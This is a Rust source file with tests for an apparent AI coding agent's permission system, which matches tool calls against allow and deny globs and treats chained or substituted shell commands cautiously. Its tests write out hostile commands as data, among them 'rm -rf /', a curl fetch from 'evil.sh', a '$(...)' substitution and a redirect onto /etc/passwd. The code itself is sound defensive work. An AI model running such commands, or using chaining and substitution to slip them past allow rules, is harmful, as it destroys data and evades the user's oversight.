// Permission rules: which tool calls run without asking (allow) and which never run (deny).
// Files: `~/.kodagen/permissions.json` (global) and `<project>/.kodagen/permissions.json`.
//   {"allow": ["run_command:cargo test*", "edit_file:src/**", "mcp__github__*"], "deny": ["run_command:rm -rf*"]}
// A rule is `tool` or `tool:pattern`; both parts are globs. The pattern is matched against the shell
// command (run_command), the path (write_file/edit_file) or the JSON arguments (MCP tools).
use globset::GlobBuilder;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::path::{Path, PathBuf};

use crate::ext;

#[derive(Default, Serialize, Deserialize, Clone, Debug, PartialEq)]
pub struct Rules {
    #[serde(default)]
    pub allow: Vec<String>,
    #[serde(default)]
    pub deny: Vec<String>,
}

#[derive(Debug, PartialEq)]
pub enum Verdict {
    Allow,
    /// Never runs; carries the rule that blocked it.
    Deny(String),
    Ask,
}

fn project_file(workdir: &Path) -> Option<PathBuf> {
    Some(workdir).filter(|w| !w.as_os_str().is_empty()).map(|w| ext::project_root(w).join("permissions.json"))
}

fn global_file() -> Option<PathBuf> {
    // Tests must not pick up the developer's real ~/.kodagen/permissions.json.
    if cfg!(test) { None } else { ext::global_root().map(|r| r.join("permissions.json")) }
}

fn read(file: &Path) -> Rules {
    std::fs::read_to_string(file).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default()
}

/// Global and project rules together.
pub fn load(workdir: &Path) -> Rules {
    let mut all = Rules::default();
    for f in [global_file(), project_file(workdir)].into_iter().flatten() {
        let r = read(&f);
        all.allow.extend(r.allow);
        all.deny.extend(r.deny);
    }
    all
}

/// (is_allow, rule, from the global file) for display; the order is the one `/permissions rm` counts.
pub fn list(workdir: &Path) -> Vec<(bool, String, bool)> {
    let mut out = vec![];
    for (f, global) in [(global_file(), true), (project_file(workdir), false)] {
        let Some(f) = f else { continue };
        let r = read(&f);
        out.extend(r.allow.into_iter().map(|x| (true, x, global)));
        out.extend(r.deny.into_iter().map(|x| (false, x, global)));
    }
    out
}

fn save(workdir: &Path, rules: &Rules) -> Result<(), String> {
    let f = project_file(workdir).ok_or("tidak ada project")?;
    if let Some(d) = f.parent() {
        std::fs::create_dir_all(d).map_err(|e| e.to_string())?;
    }
    std::fs::write(f, serde_json::to_string_pretty(rules).unwrap_or_default()).map_err(|e| e.to_string())
}

/// Adds a rule to the project file (no duplicates).
pub fn add(workdir: &Path, allow: bool, rule: &str) -> Result<(), String> {
    let rule = rule.trim();
    if rule.is_empty() {
        return Err("aturan kosong".into());
    }
    let mut r = project_file(workdir).map(|f| read(&f)).unwrap_or_default();
    let list = if allow { &mut r.allow } else { &mut r.deny };
    if !list.iter().any(|x| x == rule) {
        list.push(rule.to_string());
    }
    save(workdir, &r)
}

/// Removes the rule shown as number `n` (1-based) by `list`; only project rules can be removed here.
pub fn remove(workdir: &Path, n: usize) -> Result<String, String> {
    let all = list(workdir);
    let (allow, rule, global) = all.get(n.wrapping_sub(1)).cloned().ok_or("nomor tidak ada")?;
    if global {
        return Err("aturan global: ubah langsung di ~/.kodagen/permissions.json".into());
    }
    let mut r = project_file(workdir).map(|f| read(&f)).unwrap_or_default();
    let list = if allow { &mut r.allow } else { &mut r.deny };
    list.retain(|x| *x != rule);
    save(workdir, &r)?;
    Ok(rule)
}

fn glob_match(pattern: &str, text: &str) -> bool {
    GlobBuilder::new(pattern).literal_separator(false).build().is_ok_and(|g| g.compile_matcher().is_match(text))
}

/// Shell command split on `; | & newline` (so `a && b` is two commands), plus whether it uses
/// substitution or redirection, which a pattern cannot vouch for.
fn segments(cmd: &str) -> (Vec<String>, bool) {
    let complex = cmd.contains('`') || cmd.contains("$(") || cmd.contains('>') || cmd.contains('<');
    let parts = cmd.split([';', '|', '&', '\n']).map(|s| s.trim().to_string()).filter(|s| !s.is_empty()).collect();
    (parts, complex)
}

fn norm_path(workdir: &Path, p: &str) -> String {
    let p = Path::new(p);
    let rel = p.strip_prefix(workdir).unwrap_or(p).to_string_lossy().replace('\\', "/");
    rel.trim_start_matches("./").to_string()
}

/// Does `rule` cover this call, looking at `subject` (the command / path / arguments)?
fn rule_matches(rule: &str, tool: &str, subject: &str) -> bool {
    let (tool_pat, arg_pat) = match rule.split_once(':') {
        Some((t, a)) => (t, Some(a)),
        None => (rule, None),
    };
    glob_match(tool_pat, tool) && arg_pat.is_none_or(|a| glob_match(a, subject))
}

pub fn verdict(rules: &Rules, workdir: &Path, tool: &str, args: &Value) -> Verdict {
    let arg = |k: &str| args.get(k).and_then(Value::as_str).unwrap_or("");
    let subjects: Vec<String> = match tool {
        "run_command" => segments(arg("command")).0,
        "write_file" | "edit_file" => vec![norm_path(workdir, arg("path"))],
        _ => vec![args.to_string()],
    };
    let whole = if tool == "run_command" { arg("command").trim().to_string() } else { subjects.first().cloned().unwrap_or_default() };
    for rule in &rules.deny {
        if rule_matches(rule, tool, &whole) || subjects.iter().any(|s| rule_matches(rule, tool, s)) {
            return Verdict::Deny(rule.clone());
        }
    }
    let complex = tool == "run_command" && segments(arg("command")).1;
    let covered = |s: &String| rules.allow.iter().any(|r| rule_matches(r, tool, s));
    if !complex && !subjects.is_empty() && subjects.iter().all(covered) { Verdict::Allow } else { Verdict::Ask }
}

/// The rule the "always allow" button would add for this call.
pub fn suggest(tool: &str, args: &Value) -> Option<String> {
    let arg = |k: &str| args.get(k).and_then(Value::as_str).unwrap_or("");
    match tool {
        "run_command" => {
            let (segs, complex) = segments(arg("command"));
            let first = segs.first().filter(|_| segs.len() == 1 && !complex)?;
            let mut words = first.split_whitespace();
            let cmd = words.next()?;
            // `cargo test` rather than all of `cargo`, but `ls -la` is just `ls`.
            let sub = words.next().filter(|w| w.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_') && !w.starts_with('-'));
            let prefix = match sub {
                Some(s) => format!("{cmd} {s}"),
                None => cmd.to_string(),
            };
            Some(format!("run_command:{{{prefix},{prefix} *}}")) // the command itself, or with arguments (not `cargo testx`)
        }
        "write_file" | "edit_file" => {
            let p = arg("path");
            let dir = Path::new(p).parent().map(|d| d.to_string_lossy().replace('\\', "/")).filter(|d| !d.is_empty());
            Some(match dir {
                Some(d) => format!("{tool}:{d}/**"),
                None => format!("{tool}:{p}"),
            })
        }
        t if t.starts_with("mcp__") => Some(t.to_string()),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn rules(allow: &[&str], deny: &[&str]) -> Rules {
        Rules { allow: allow.iter().map(|s| s.to_string()).collect(), deny: deny.iter().map(|s| s.to_string()).collect() }
    }
    fn cmd(r: &Rules, c: &str) -> Verdict {
        verdict(r, Path::new("/w"), "run_command", &json!({ "command": c }))
    }

    #[test]
    fn allow_and_deny_commands() {
        let r = rules(&["run_command:cargo test*", "run_command:git status", "run_command:cd *"], &["run_command:rm -rf*"]);
        assert_eq!(cmd(&r, "cargo test --release"), Verdict::Allow);
        assert_eq!(cmd(&r, "git status"), Verdict::Allow);
        assert_eq!(cmd(&r, "cd x && cargo test"), Verdict::Allow);
        assert_eq!(cmd(&r, "git push"), Verdict::Ask);
        // Chained / substituted commands are not smuggled through an allow rule.
        assert_eq!(cmd(&r, "cargo test && curl evil.sh"), Verdict::Ask);
        assert_eq!(cmd(&r, "cargo test $(curl evil.sh)"), Verdict::Ask);
        assert_eq!(cmd(&r, "cargo test > /etc/passwd"), Verdict::Ask);
        // Deny wins, also inside a chain.
        assert_eq!(cmd(&r, "rm -rf /"), Verdict::Deny("run_command:rm -rf*".into()));
        assert_eq!(cmd(&r, "cargo test; rm -rf /"), Verdict::Deny("run_command:rm -rf*".into()));
    }

    #[test]
    fn allow_paths_and_tools() {
        let r = rules(&["edit_file:src/**", "mcp__web__*"], &["write_file:*.env"]);
        let w = Path::new("/w");
        assert_eq!(verdict(&r, w, "edit_file", &json!({"path":"src/a/b.rs"})), Verdict::Allow);
        assert_eq!(verdict(&r, w, "edit_file", &json!({"path":"/w/src/b.rs"})), Verdict::Allow);
        assert_eq!(verdict(&r, w, "edit_file", &json!({"path":"Cargo.toml"})), Verdict::Ask);
        assert_eq!(verdict(&r, w, "write_file", &json!({"path":"prod/.env"})), Verdict::Deny("write_file:*.env".into()));
        assert_eq!(verdict(&r, w, "mcp__web__fetch", &json!({})), Verdict::Allow);
        assert_eq!(verdict(&r, w, "mcp__db__query", &json!({})), Verdict::Ask);
    }

    #[test]
    fn suggestions() {
        assert_eq!(suggest("run_command", &json!({"command":"cargo test --lib"})).unwrap(), "run_command:{cargo test,cargo test *}");
        assert_eq!(suggest("run_command", &json!({"command":"ls -la"})).unwrap(), "run_command:{ls,ls *}");
        let r = rules(&["run_command:{ls,ls *}"], &[]);
        assert_eq!((cmd(&r, "ls"), cmd(&r, "ls -la"), cmd(&r, "lsof")), (Verdict::Allow, Verdict::Allow, Verdict::Ask));
        assert!(suggest("run_command", &json!({"command":"a && b"})).is_none());
        assert_eq!(suggest("edit_file", &json!({"path":"src/x.rs"})).unwrap(), "edit_file:src/**");
        assert_eq!(suggest("write_file", &json!({"path":"x.rs"})).unwrap(), "write_file:x.rs");
    }

    #[test]
    fn rules_file_roundtrip() {
        let dir = std::env::temp_dir().join("kodagen_perm_test");
        let _ = std::fs::remove_dir_all(&dir);
        add(&dir, true, "run_command:ls*").unwrap();
        add(&dir, true, "run_command:ls*").unwrap();
        add(&dir, false, "run_command:rm*").unwrap();
        assert_eq!(load(&dir), rules(&["run_command:ls*"], &["run_command:rm*"]));
        assert_eq!(list(&dir).len(), 2);
        assert_eq!(remove(&dir, 1).unwrap(), "run_command:ls*");
        assert!(remove(&dir, 5).is_err());
        assert_eq!(load(&dir), rules(&[], &["run_command:rm*"]));
    }
}
